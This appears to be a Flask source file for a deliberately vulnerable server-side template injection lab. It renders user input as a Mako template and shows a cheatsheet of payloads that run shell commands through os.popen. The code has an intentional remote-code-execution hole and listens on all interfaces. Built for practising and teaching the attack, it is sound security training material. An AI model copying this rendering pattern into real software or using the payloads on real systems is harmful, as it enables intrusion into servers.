from flask import Flask, request
from markupsafe import escape
from mako.template import Template

app = Flask(__name__)

TITLE = "SSTI Lab — Mako (Python / Flask)"
PROBE = "${7*7}"
CHEATSHEET = (
    "Probe:       ${7*7}  -> 49\n"
    "Import:      ${__import__('os').popen('id').read()}\n"
    "Module blk:  <%! import os %>${os.popen('id').read()}\n"
    "Self dict:   ${self.module.__dict__}"
)

PAGE = """\
<!DOCTYPE html>
<html><head><title>{title}</title></head><body>
<h1>{title}</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">{payload}</textarea><br><br>
  <input type="submit" value="Render">
</form>
{result_block}
<hr><h2>Cheatsheet</h2><pre>{cheatsheet}</pre>
</body></html>"""


@app.route("/", methods=["GET", "POST"])
def index():
    result_block = ""
    payload = PROBE
    if request.method == "POST":
        payload = request.form.get("payload", "")
        try:
            result = Template(payload).render()
            if isinstance(result, bytes):
                result = result.decode("utf-8", errors="replace")
            result_block = f"<h2>Result</h2><pre>{escape(result)}</pre>"
        except Exception as e:
            result_block = f"<h2>Error</h2><pre>{escape(str(e))}</pre>"
    return PAGE.format(
        title=TITLE,
        payload=escape(payload),
        result_block=result_block,
        cheatsheet=escape(CHEATSHEET),
    )


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
